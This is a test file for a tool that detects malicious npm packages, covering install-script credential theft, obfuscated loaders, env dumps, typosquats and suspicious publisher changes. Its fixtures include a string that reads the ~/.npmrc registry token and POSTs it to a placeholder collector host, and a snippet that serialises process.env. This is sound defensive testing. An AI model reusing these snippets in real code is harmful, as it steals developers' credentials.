import { describe, expect, it } from 'vitest';
import { gzipSync } from 'node:zlib';
import { registrySignals, readTar, unpackTarball } from '../src/deps/registry.js';
import {
  analyzePackage,
  editDistance,
  FINDING_SCORE,
  scoreSignals,
  typosquatTarget,
} from '../src/deps/signals.js';
import { CLEAN, MALICIOUS } from './helpers/deps-corpus.js';
import { makeTar } from './helpers/fixtures.js';

function flagged(pkg: (typeof CLEAN)[number]): boolean {
  const { score, hard } = scoreSignals(analyzePackage(pkg));
  return hard || score >= FINDING_SCORE;
}

describe('synthetic corpus', () => {
  // The README quotes these two rates; keep them in step with it.
  it('flags every malicious-shaped package', () => {
    const missed = MALICIOUS.filter((pkg) => !flagged(pkg)).map((pkg) => pkg.name);
    expect(missed).toEqual([]);
    expect(MALICIOUS).toHaveLength(6);
  });

  it('flags none of the legitimate look-alikes', () => {
    const wrong = CLEAN.filter(flagged).map((pkg) => pkg.name);
    expect(wrong).toEqual([]);
    expect(CLEAN).toHaveLength(8);
  });
});

describe('analyzePackage', () => {
  const ids = (name: string) => {
    const pkg = [...MALICIOUS, ...CLEAN].find((p) => p.name === name)!;
    return analyzePackage(pkg)
      .map((s) => s.id)
      .sort();
  };

  it('treats credential reads inside an install script as a hard signal', () => {
    const signals = analyzePackage(MALICIOUS[0]);
    const hard = signals.filter((s) => s.hard).map((s) => s.id);
    expect(hard).toEqual(['install-script-credentials']);
    expect(signals.find((s) => s.id === 'install-script-credentials')?.file).toBe(
      'scripts/setup.js',
    );
  });

  it('recognises a payload that is decoded and executed', () => {
    expect(ids('corpus-obfuscated-loader')).toEqual(['eval-of-decoded', 'obfuscation']);
  });

  it('recognises download-and-execute in the install command itself, and the typosquat', () => {
    expect(ids('expresss')).toEqual([
      'download-and-execute',
      'exfil-endpoint',
      'install-script',
      'typosquat',
    ]);
  });

  it('recognises an environment dump sent to a webhook', () => {
    expect(ids('corpus-env-exfil')).toEqual(['env-dump', 'exfil-endpoint']);
  });

  it('scores a routine native build step lower than an arbitrary install command', () => {
    const routine = analyzePackage(CLEAN[1]).find((s) => s.id === 'install-script');
    const custom = analyzePackage(CLEAN[4]).find((s) => s.id === 'install-script');
    expect(routine?.weight).toBe(1);
    expect(custom?.weight).toBe(2);
  });

  it('notes an install-time download without calling it a finding', () => {
    const signals = analyzePackage(CLEAN[4]);
    expect(signals.map((s) => s.id).sort()).toEqual([
      'install-script',
      'install-script-network',
      'install-script-shell',
    ]);
    expect(scoreSignals(signals)).toEqual({ score: 5, hard: false });
  });

  it('gives plain network or process use no score at all', () => {
    expect(ids('corpus-http-client')).toEqual([]);
    expect(ids('corpus-cli-runner')).toEqual([]);
    expect(ids('corpus-template-engine')).toEqual([]);
  });

  it('does not mistake an embedded data URI for an encoded payload', () => {
    expect(ids('corpus-ui-bundle')).toEqual([]);
  });

  it('keeps a short excerpt of the matching code', () => {
    const signal = analyzePackage(MALICIOUS[3]).find((s) => s.id === 'env-dump');
    expect(signal?.excerpt).toBe('const body = JSON.stringify(process.env);');
  });
});

describe('patterns tuned against real packages', () => {
  const idsOf = (content: string) =>
    analyzePackage({ name: 'sample', manifest: {}, files: [{ path: 'index.js', content }] }).map(
      (s) => s.id,
    );

  it('does not treat a method named fetch, or a list of config file names, as exfiltration', () => {
    // The shape that misfired on a bundled test runner: a config-name list and a fetch() method.
    const bundled =
      'const CONFIG_FILES = [".npmrc", ".yarnrc"];\nclass Loader {\n  async fetch(url, importer) {\n    return this.load(url);\n  }\n}\n';
    expect(idsOf(bundled)).toEqual([]);
  });

  it('still catches a real read of the registry token followed by a network call', () => {
    const stealer =
      "const t = fs.readFileSync(home + '/.npmrc', 'utf8');\nconst r = await fetch('https://collector.example.invalid', { method: 'POST', body: t });\n";
    expect(idsOf(stealer).sort()).toEqual(['credential-access', 'credential-and-network']);
  });
});

describe('typosquatTarget', () => {
  it('finds names one edit from a popular package', () => {
    expect(typosquatTarget('expresss')).toBe('express');
    expect(typosquatTarget('lodahs')).toBe('lodash');
    expect(typosquatTarget('reqeust')).toBe('request');
    expect(typosquatTarget('reactdom')).toBe('react-dom');
    expect(typosquatTarget('jsonwebtokens')).toBe('jsonwebtoken');
  });

  it('leaves popular packages, established neighbours, scoped and unrelated names alone', () => {
    for (const name of [
      'express',
      'preact',
      'color',
      '@types/lodash',
      'left-pad',
      'my-internal-tool',
      'koa',
    ]) {
      expect(typosquatTarget(name)).toBeUndefined();
    }
  });

  it('measures edit distance, counting a swap of neighbours as one edit', () => {
    expect(editDistance('lodash', 'lodash')).toBe(0);
    expect(editDistance('lodash', 'lodahs')).toBe(1);
    expect(editDistance('lodash', 'lodas')).toBe(1);
    expect(editDistance('lodash', 'express')).toBeGreaterThan(2);
  });
});

describe('registrySignals', () => {
  const now = Date.parse('2026-06-15T00:00:00Z');
  const packument = {
    repository: { url: 'https://example.invalid/repo.git' },
    time: { '1.0.0': '2025-01-01T00:00:00Z', '1.0.1': '2026-06-12T00:00:00Z' },
    versions: {
      '1.0.0': { _npmUser: { name: 'alice' } },
      '1.0.1': { _npmUser: { name: 'mallory' } },
    },
  };

  it('flags a fresh version published by someone new', () => {
    expect(registrySignals('1.0.1', packument, now).map((s) => s.id)).toEqual([
      'recently-published',
      'publisher-changed',
    ]);
  });

  it('is quiet about an old version from the usual publisher', () => {
    expect(registrySignals('1.0.0', packument, now)).toEqual([]);
  });

  it('flags a package with no source repository', () => {
    const bare = { time: { '1.0.0': '2020-01-01T00:00:00Z' }, versions: { '1.0.0': {} } };
    expect(registrySignals('1.0.0', bare, now).map((s) => s.id)).toEqual(['no-repository']);
  });
});

describe('tarballs', () => {
  const tar = makeTar({
    'package/package.json': JSON.stringify({ name: 'demo', scripts: { postinstall: 'node a.js' } }),
    'package/a.js': 'console.log(1);',
    'package/README.md': '# demo',
    [`package/${'deep/'.repeat(30)}long.js`]: 'module.exports = 1;',
  });

  it('reads regular files, including names longer than the header field', () => {
    const files = readTar(tar);
    expect(files.map((f) => f.path)).toContain('package/a.js');
    expect(files.find((f) => f.path.endsWith('long.js'))?.data.toString()).toBe(
      'module.exports = 1;',
    );
  });

  it('unpacks an npm tarball into a manifest and its code files only', () => {
    const pkg = unpackTarball('demo', gzipSync(tar));
    expect(pkg.manifest.scripts).toEqual({ postinstall: 'node a.js' });
    expect(pkg.files.map((f) => f.path).sort()).toEqual(['a.js', `${'deep/'.repeat(30)}long.js`]);
  });
});
